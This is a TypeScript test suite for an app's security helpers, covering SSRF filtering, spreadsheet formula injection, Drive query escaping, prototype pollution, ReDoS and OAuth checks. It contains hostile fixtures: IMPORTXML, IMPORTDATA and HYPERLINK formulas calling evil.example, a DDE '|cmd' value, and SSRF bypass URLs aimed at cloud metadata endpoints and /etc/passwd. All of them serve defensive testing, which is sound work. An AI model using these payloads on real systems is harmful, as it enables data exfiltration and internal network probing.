import assert from "node:assert/strict";
import test from "node:test";
import {
  buildCspHeader,
  createConcurrencyLimiter,
  decodeBase64Image,
  extractOgImageFromHtml,
  extractRequestToken,
  hasRequiredGoogleScope,
  isForbiddenObjectKey,
  isPrivateOrReservedIp,
  isSafeHttpUrl,
  parseAllowedEmails,
  PayloadTooLargeError,
  readBodyWithLimit,
  safeJsonParse,
  sameOriginApiGuard,
  shouldRequireApiAuth,
  verifyOAuthAudience,
} from "../ai/security.ts";
import { shouldLookupBarcodesOnline } from "../ai/barcode.ts";
import { checkOwnership } from "../shared/ownership.ts";
import type { Request, Response } from "express";
import { sanitizeStoredCategories } from "../src/lib/defaultCategories.ts";
import { WORKSPACE_SCOPES } from "../src/lib/firebaseAuth.ts";
import { isSafePendingWriteUrl } from "../src/lib/pendingWrites.ts";
import {
  buildImageFormula,
  isSafeImageFormula,
  safeExternalHref,
  sanitizeSheetCell,
} from "../src/lib/driveImage.ts";
import { isImageFile, safeClientRasterMime } from "../src/lib/heic.ts";
import { comparableValue } from "../shared/barcodeText.ts";
import {
  escapeDriveQueryLiteral,
  sanitizeDriveId,
} from "../src/lib/workspaceApi.ts";

test("isPrivateOrReservedIp blocks loopback, RFC1918, Docker, CGNAT, metadata, and IPv6 private ranges", () => {
  const blocked = [
    "0.0.0.0",
    "127.0.0.1",
    "127.255.255.254",
    "10.0.0.1",
    "100.64.0.1",
    "169.254.169.254",
    "172.16.0.1",
    "172.17.0.1",
    "172.31.255.255",
    "192.168.1.1",
    "224.0.0.1",
    "255.255.255.255",
    "::",
    "::1",
    "::ffff:127.0.0.1",
    "::ffff:169.254.169.254",
    "64:ff9b::7f00:1",
    "fc00::1",
    "fd12:3456:789a::1",
    "fe80::1",
    "ff02::1",
  ];
  for (const ip of blocked) {
    assert.equal(isPrivateOrReservedIp(ip), true, `expected ${ip} to be blocked`);
  }

  const allowed = [
    "8.8.8.8",
    "1.1.1.1",
    "172.15.255.255",
    "172.32.0.1",
    "2606:4700:4700::1111",
  ];
  for (const ip of allowed) {
    assert.equal(isPrivateOrReservedIp(ip), false, `expected ${ip} to be allowed`);
  }
});

test("isSafeHttpUrl rejects internal hosts, non-http schemes, credentials, and non-canonical IPs", () => {
  assert.equal(isSafeHttpUrl("https://lh3.googleusercontent.com/d/abc123"), true);
  assert.equal(isSafeHttpUrl("http://covers.openlibrary.org/b/id/1-L.jpg"), true);

  const unsafe = [
    "javascript:alert(1)",
    "file:///etc/passwd",
    "ftp://example.com/photo.jpg",
    "http://localhost:11434/api/tags",
    "http://host.docker.internal:18881/v1/models",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/latest/meta-data/",
    "http://172.17.0.2:3000/api/health",
    "http://[::1]:3000/",
    "http://[::ffff:127.0.0.1]/",
    "http://2130706433/",
    "http://0x7f000001/",
    "http://0177.0.0.1/",
    "https://user:pass@example.com/img.jpg",
  ];
  for (const url of unsafe) {
    assert.equal(isSafeHttpUrl(url), false, `expected ${url} to be rejected`);
  }
});

test("decodeBase64Image enforces byte limits", () => {
  const small = Buffer.from("hello").toString("base64");
  assert.equal(decodeBase64Image(small, 16).toString("utf8"), "hello");
  assert.throws(() => decodeBase64Image(small, 3), PayloadTooLargeError);
  assert.throws(() => decodeBase64Image("", 16), PayloadTooLargeError);
});

test("createConcurrencyLimiter enforces max concurrency and queue overflow", async () => {
  const limit = createConcurrencyLimiter(1, 1);
  let releaseFirst!: () => void;
  const p1 = limit(
    () =>
      new Promise<string>((resolve) => {
        releaseFirst = () => resolve("first");
      })
  );
  const p2 = limit(async () => "second");
  await assert.rejects(() => limit(async () => "third"), { status: 429 });
  releaseFirst();
  assert.deepEqual(await Promise.all([p1, p2]), ["first", "second"]);
});

test("parseAllowedEmails normalizes comma-separated addresses and buildCspHeader restricts framing", () => {
  assert.deepEqual(
    [...parseAllowedEmails(" Alice@Example.com, bob@test.org , ")],
    ["alice@example.com", "bob@test.org"]
  );
  const csp = buildCspHeader(true);
  assert.match(csp, /frame-ancestors 'none'/);
  assert.doesNotMatch(csp, /script-src[^;]*'unsafe-inline'/);
});

test("safeExternalHref permits only clean http/https URLs without credentials", () => {
  assert.equal(safeExternalHref("https://drive.google.com/file/d/123/view"), "https://drive.google.com/file/d/123/view");
  assert.equal(safeExternalHref("javascript:alert(1)"), "");
  assert.equal(safeExternalHref("data:text/html,<script>alert(1)</script>"), "");
  assert.equal(safeExternalHref("https://user:secret@example.com/x"), "");
});

test("sanitizeSheetCell neutralizes formula injection while preserving safe IMAGE formulas and numbers", () => {
  assert.equal(sanitizeSheetCell(19.95), 19.95);
  assert.equal(sanitizeSheetCell("Spider-Man #1"), "Spider-Man #1");
  assert.equal(sanitizeSheetCell("=IMPORTXML(\"https://evil.example\",\"//a\")"), "'=IMPORTXML(\"https://evil.example\",\"//a\")");
  assert.equal(sanitizeSheetCell("  +SUM(A1:A2)"), "'  +SUM(A1:A2)");
  assert.equal(sanitizeSheetCell("-10+A1"), "'-10+A1");
  assert.equal(sanitizeSheetCell("@HYPERLINK(\"https://evil.example\")"), "'@HYPERLINK(\"https://evil.example\")");

  const validImg = buildImageFormula("https://lh3.googleusercontent.com/d/file_123=w400");
  assert.equal(validImg, '=IMAGE("https://lh3.googleusercontent.com/d/file_123=w400")');
  assert.equal(isSafeImageFormula(validImg), true);
  assert.equal(sanitizeSheetCell(validImg), validImg);

  // Reject breakout attempts inside =IMAGE(...)
  const breakout = '=IMAGE("https://example.com/a.jpg")&IMPORTDATA("https://evil.example")';
  assert.equal(isSafeImageFormula(breakout), false);
  assert.equal(sanitizeSheetCell(breakout), `'${breakout}`);
  assert.equal(buildImageFormula('https://example.com/a.jpg"&A1&"'), "");
});

test("escapeDriveQueryLiteral escapes backslashes before quotes and sanitizeDriveId validates IDs", () => {
  assert.equal(escapeDriveQueryLiteral("Bob's \\ Comics"), "Bob\\'s \\\\ Comics");
  assert.equal(escapeDriveQueryLiteral("Trailing\\"), "Trailing\\\\");
  assert.equal(sanitizeDriveId("1AbC_dEf-99"), "1AbC_dEf-99");
  assert.equal(sanitizeDriveId("root"), "root");
  assert.throws(() => sanitizeDriveId("abc' or name contains 'x"));
});

test("sanitizeSheetCell neutralizes Unicode zero-width prefixes, fullwidth operators, and DDE pipes", () => {
  assert.equal(sanitizeSheetCell("\uFEFF=IMPORTDATA(\"https://evil.example\")"), "'\uFEFF=IMPORTDATA(\"https://evil.example\")");
  assert.equal(sanitizeSheetCell("\u200B+1+1"), "'\u200B+1+1");
  assert.equal(sanitizeSheetCell("|cmd"), "'|cmd");
  assert.equal(sanitizeSheetCell("＝SUM(A1:A5)"), "'＝SUM(A1:A5)");
  assert.equal(sanitizeSheetCell("\x00=A1"), "'\x00=A1");
});

test("verifyOAuthAudience enforces exact client or same Google project across aud and azp", () => {
  const expected = "1234567890-abcdef123456.apps.googleusercontent.com";
  assert.equal(verifyOAuthAudience(expected, { aud: expected }), true);
  assert.equal(verifyOAuthAudience(expected, { azp: expected }), true);
  assert.equal(
    verifyOAuthAudience(expected, {
      aud: "1234567890-firebaseclient99.apps.googleusercontent.com",
    }),
    true
  );
  assert.equal(verifyOAuthAudience(expected, {}), false);
  assert.equal(verifyOAuthAudience(expected, { aud: "1234567890-evil.example.com" }), false);
  assert.equal(
    verifyOAuthAudience(expected, {
      aud: expected,
      azp: "9999999999-otherproject.apps.googleusercontent.com",
    }),
    false
  );
});

test("sameOriginApiGuard blocks cross-site Sec-Fetch-Site without Origin and non-JSON POSTs", () => {
  const callGuard = (method: string, headers: Record<string, string>) => {
    let statusCode = 200;
    let passed = false;
    const req = {
      method,
      header: (name: string) => headers[name.toLowerCase()],
    } as unknown as Request;
    const res = {
      status(code: number) {
        statusCode = code;
        return this;
      },
      json() {
        return this;
      },
    } as unknown as Response;
    sameOriginApiGuard(req, res, () => {
      passed = true;
    });
    return { statusCode, passed };
  };

  assert.deepEqual(
    callGuard("GET", { host: "localhost:3000", "sec-fetch-site": "cross-site" }),
    { statusCode: 403, passed: false }
  );
  assert.deepEqual(
    callGuard("POST", { host: "localhost:3000", "content-type": "text/plain" }),
    { statusCode: 415, passed: false }
  );
  assert.deepEqual(
    callGuard("POST", {
      host: "localhost:3000",
      origin: "http://localhost:3000",
      "sec-fetch-site": "same-origin",
      "content-type": "application/json; charset=utf-8",
    }),
    { statusCode: 200, passed: true }
  );
});

test("isImageFile accepts safe raster images and HEIC while rejecting SVG files", () => {
  assert.equal(isImageFile(new File(["x"], "cover.jpg", { type: "image/jpeg" })), true);
  assert.equal(isImageFile(new File(["x"], "photo.HEIC", { type: "image/heic" })), true);
  assert.equal(isImageFile(new File(["<svg/>"], "xss.svg", { type: "image/svg+xml" })), false);
  assert.equal(isImageFile(new File(["<svg/>"], "xss.svg", { type: "" })), false);
  assert.equal(isImageFile(new File(["<svg/>"], "renamed.jpg", { type: "image/svg+xml" })), false);
});

test("extractOgImageFromHtml and safeJsonParse run in linear time on adversarial inputs", () => {
  const html = `<html><head>
    <meta property="og:image" content="/covers/1.jpg">
    <meta content="https://cdn.example.com/2.png" name="twitter:image">
  </head></html>`;
  assert.deepEqual(extractOgImageFromHtml(html, "https://shop.example.com/item"), [
    "https://shop.example.com/covers/1.jpg",
    "https://cdn.example.com/2.png",
  ]);

  const adversarialHtml = '<meta property="og:image" '.repeat(8000);
  const t0 = performance.now();
  assert.deepEqual(extractOgImageFromHtml(adversarialHtml, "https://example.com"), []);
  assert.ok(performance.now() - t0 < 200, "extractOgImageFromHtml must stay fast on unclosed tags");

  assert.deepEqual(safeJsonParse("```json\n{\"ok\":1}\n```", {}), { ok: 1 });
  const unclosedJson = "{" + "\"a\":1,".repeat(20_000);
  const t1 = performance.now();
  assert.deepEqual(safeJsonParse(unclosedJson, { fallback: true }), { fallback: true });
  assert.ok(performance.now() - t1 < 200, "safeJsonParse must stay fast on unclosed braces");
});

test("prototype keys (__proto__, constructor, prototype) are rejected in categories and ownership search", () => {
  assert.equal(isForbiddenObjectKey("__proto__"), true);
  assert.equal(isForbiddenObjectKey("constructor"), true);
  assert.equal(isForbiddenObjectKey("prototype"), true);
  assert.equal(isForbiddenObjectKey("titulo"), false);

  const sanitized = sanitizeStoredCategories([
    {
      nombre: "Test",
      descripcion: "Desc",
      campos: [
        { key: "__proto__", label: "Bad", description: "", tipo: "text" },
        { key: "constructor", label: "Bad2", description: "", tipo: "text" },
        { key: "titulo", label: "Título", description: "", tipo: "text" },
      ],
    },
    { nombre: "Broken", campos: "not-an-array" },
  ]);
  assert.equal(sanitized.length, 1);
  assert.deepEqual(
    sanitized[0].campos.map((c) => c.key),
    ["titulo"]
  );

  const res = checkOwnership(
    {
      queryText: "polluted",
      catalog: [
        {
          id: "1",
          coleccion: "C",
          fila: 2,
          resumen: "__proto__: polluted · Título: Batman",
        },
      ],
    },
    (es) => es
  );
  assert.equal(res.status, "not_owned");
  assert.equal(({} as Record<string, unknown>).polluted, undefined);
});

test("shouldRequireApiAuth requires auth for public IPs or proxied traffic even when AI_LOCAL_ONLY=true", () => {
  const prevLocal = process.env.AI_LOCAL_ONLY;
  const prevReqAuth = process.env.API_REQUIRE_AUTH;
  const prevAllowed = process.env.ALLOWED_EMAILS;
  process.env.AI_LOCAL_ONLY = "true";
  delete process.env.API_REQUIRE_AUTH;
  delete process.env.ALLOWED_EMAILS;

  const mockReq = (ip: string, headers: Record<string, string> = {}) =>
    ({
      ip,
      socket: { remoteAddress: ip },
      header: (name: string) => headers[name.toLowerCase()],
    }) as unknown as Request;

  try {
    assert.equal(shouldRequireApiAuth(mockReq("127.0.0.1")), false);
    assert.equal(shouldRequireApiAuth(mockReq("172.17.0.1")), false);
    assert.equal(shouldRequireApiAuth(mockReq("203.0.114.9")), true);
    assert.equal(
      shouldRequireApiAuth(mockReq("127.0.0.1", { "x-forwarded-for": "203.0.114.9" })),
      true
    );
  } finally {
    if (prevLocal === undefined) delete process.env.AI_LOCAL_ONLY;
    else process.env.AI_LOCAL_ONLY = prevLocal;
    if (prevReqAuth === undefined) delete process.env.API_REQUIRE_AUTH;
    else process.env.API_REQUIRE_AUTH = prevReqAuth;
    if (prevAllowed === undefined) delete process.env.ALLOWED_EMAILS;
    else process.env.ALLOWED_EMAILS = prevAllowed;
  }
});

test("shouldLookupBarcodesOnline disables external lookups in AI_LOCAL_ONLY mode unless overridden", () => {
  const prevLocal = process.env.AI_LOCAL_ONLY;
  const prevBarcode = process.env.BARCODE_ONLINE_LOOKUP;
  try {
    process.env.AI_LOCAL_ONLY = "true";
    delete process.env.BARCODE_ONLINE_LOOKUP;
    assert.equal(shouldLookupBarcodesOnline(), false);

    process.env.BARCODE_ONLINE_LOOKUP = "true";
    assert.equal(shouldLookupBarcodesOnline(), true);

    process.env.AI_LOCAL_ONLY = "false";
    delete process.env.BARCODE_ONLINE_LOOKUP;
    assert.equal(shouldLookupBarcodesOnline(), true);

    process.env.BARCODE_ONLINE_LOOKUP = "false";
    assert.equal(shouldLookupBarcodesOnline(), false);
  } finally {
    if (prevLocal === undefined) delete process.env.AI_LOCAL_ONLY;
    else process.env.AI_LOCAL_ONLY = prevLocal;
    if (prevBarcode === undefined) delete process.env.BARCODE_ONLINE_LOOKUP;
    else process.env.BARCODE_ONLINE_LOOKUP = prevBarcode;
  }
});

test("extractRequestToken accepts Base64-padded OAuth tokens and rejects malformed headers", () => {
  const mockReq = (headers: Record<string, string>) =>
    ({
      header: (name: string) => headers[name.toLowerCase()],
    }) as unknown as Request;

  const padded = "ya29.a0AfH6SMBx_test-token+slash/pad==";
  assert.equal(extractRequestToken(mockReq({ authorization: `Bearer ${padded}` })), padded);
  assert.equal(extractRequestToken(mockReq({ "x-google-token": padded })), padded);
  assert.equal(extractRequestToken(mockReq({ authorization: "Bearer short" })), "");
  assert.equal(extractRequestToken(mockReq({ authorization: `Bearer ${padded} injected` })), "");
  assert.equal(extractRequestToken(mockReq({ "x-google-token": "bad\ntoken_with_newline_12345" })), "");
});

test("WORKSPACE_SCOPES includes userinfo.email for ALLOWED_EMAILS and excludes cloud-platform", () => {
  const scopes = [...WORKSPACE_SCOPES] as string[];
  assert.equal(scopes.includes("openid"), true);
  assert.equal(scopes.includes("https://www.googleapis.com/auth/userinfo.email"), true);
  assert.equal(scopes.includes("https://www.googleapis.com/auth/cloud-platform"), false);
});

test("readBodyWithLimit enforces streaming byte caps even without Content-Length", async () => {
  const smallResp = new Response(new Uint8Array([1, 2, 3, 4]));
  const buf = await readBodyWithLimit(smallResp, 8);
  assert.equal(buf.byteLength, 4);

  const oversizedResp = new Response(new Uint8Array(64));
  await assert.rejects(() => readBodyWithLimit(oversizedResp, 16), /exceeded 16 bytes/);
});

test("isSafePendingWriteUrl restricts queued OAuth writes strictly to Google Sheets v4 over HTTPS", () => {
  assert.equal(
    isSafePendingWriteUrl("https://sheets.googleapis.com/v4/spreadsheets/1AbC_dEf/values:batchUpdate"),
    true
  );
  assert.equal(isSafePendingWriteUrl("http://sheets.googleapis.com/v4/spreadsheets/1AbC/values:batchUpdate"), false);
  assert.equal(isSafePendingWriteUrl("https://evil.example/v4/spreadsheets/1AbC"), false);
  assert.equal(isSafePendingWriteUrl("https://user:pass@sheets.googleapis.com/v4/spreadsheets/1AbC"), false);
  assert.equal(isSafePendingWriteUrl("https://sheets.googleapis.com/other/path"), false);
  assert.equal(isSafePendingWriteUrl(""), false);
});

test("hasRequiredGoogleScope fails closed when scope is missing or lacks app permissions", () => {
  assert.equal(hasRequiredGoogleScope(undefined), false);
  assert.equal(hasRequiredGoogleScope(""), false);
  assert.equal(hasRequiredGoogleScope("openid https://www.googleapis.com/auth/userinfo.email"), false);
  assert.equal(
    hasRequiredGoogleScope("openid https://www.googleapis.com/auth/spreadsheets"),
    true
  );
  assert.equal(
    hasRequiredGoogleScope("https://www.googleapis.com/auth/drive.file"),
    true
  );
});

test("safeClientRasterMime whitelists raster types and blocks SVG or HTML MIME strings", () => {
  assert.equal(safeClientRasterMime("image/png; charset=utf-8"), "image/png");
  assert.equal(safeClientRasterMime("image/jpg"), "image/jpeg");
  assert.equal(safeClientRasterMime("image/webp"), "image/webp");
  assert.equal(safeClientRasterMime("image/svg+xml"), "image/jpeg");
  assert.equal(safeClientRasterMime("text/html"), "image/jpeg");
});

test("comparableValue extracts OCR tag prices and runs in linear time on adversarial OCR strings", () => {
  assert.equal(comparableValue("Comparable value: $19.95"), "19.95");
  assert.equal(comparableValue("COMPARABLEVALUE S11.00"), "11.00");
  assert.equal(comparableValue("Compare at €12,50"), "12.50");

  const adversarial = "compar".repeat(10_000);
  const t0 = performance.now();
  assert.equal(comparableValue(adversarial), "");
  assert.ok(performance.now() - t0 < 100, "comparableValue must stay linear on repeated prefixes");
});
